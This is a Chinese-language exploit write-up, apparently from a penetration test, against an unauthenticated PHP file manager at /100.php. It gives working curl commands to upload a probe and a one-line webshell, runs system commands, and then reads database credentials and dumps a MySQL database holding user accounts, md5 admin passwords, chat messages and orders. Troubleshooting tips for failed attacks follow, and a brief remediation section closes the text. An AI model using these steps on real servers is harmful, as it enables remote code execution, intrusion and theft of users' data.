# /100.php 未授权文件管理器 + 任意文件上传 → RCE（已实测）

## 前置条件
- 目标 webroot 部署了「宝塔风格文件管理器」单文件 PHP（本次为 /100.php），无任何登录/鉴权。
- 无需任何凭据；PHP 落地 webroot 即可被解析执行。

## 判据（命中即打）
1. GET /100.php → 200，页面标题「宝塔风格文件管理器」，列出 webroot 全部文件与目录，含：
   - `?dir=<路径>` 目录遍历链接（可遍历 config/、home/admin/、服务器任意目录）
   - `?dir=..&delete=..` 任意删除链接
   - `upload_file` 上传表单（无类型/内容过滤）
   - `zip_selected` 多选压缩表单
2. 上传 PHP 后 GET 落地文件返回代码执行回显。

## 复现步骤
```bash
# 1. 上传探针 PHP
echo '<?php echo "SHELLTEST-".PHP_VERSION; ?>' > t1.php
curl -X POST "https://<target>/100.php?dir=<webroot绝对路径>" \
     -F 'upload_file=@t1.php'          # → 302 上传成功
# 2. 验证 RCE
curl "https://<target>/t1.php"         # → 200 SHELLTEST-8.0.31（落地即执行）
# 3. 落地一句话马并执行
curl -X POST "https://<target>/100.php?dir=<webroot>" -F 'upload_file=@x8.php'
curl -X POST "https://<target>/x8.php" -d 'xtoken=system("id");'
# → uid=1000(www) gid=1000(www)
curl -X POST "https://<target>/x8.php" -d 'xtoken=echo php_uname();'
# → Linux <host> 5.15.0-198-generic x86_64
```

## 后利用（实测路径）
- webshell 为 www 用户，PHP disable_functions=false，exec/shell_exec/system/passthru 全可用，可直接 system()。
- 用 `?dir=` 或 zip 回读 webroot 下 `config/dbconfig.php` → MySQL 凭据（本次为弱口令，DB 仅 localhost，root 不允许远程）。
- 目标侧命令行拖库：`mysql -u<user> -p<pass> <db>`，共 29 张表；users 表 8 行，admin 口令为无盐 md5；另含 chat_messages(484)/user_sessions(88)/recharge_orders 等业务数据。

## 失败常见原因
- 上传成功但访问 404：dir 参数写的不是实际 webroot 绝对路径，先用 ?dir= 遍历确认。
- 上传 302 但执行无回显：webroot 对 .php 不解析（静态化/权限），换可解析目录再试。
- webshell 无回显：disable_functions 被启用，改用回调/pcntl 方式；本次目标未启用。
- MySQL 连不上：DB 绑定 localhost，需在目标侧 shell 内连，不能从外部直连。

## 修复建议
从 webroot 删除 100.php 及 uploads/ 下残留脚本；未鉴权 PHP 管理脚本全面排查；上传点加鉴权+类型白名单；数据库强口令、用户口令改 bcrypt。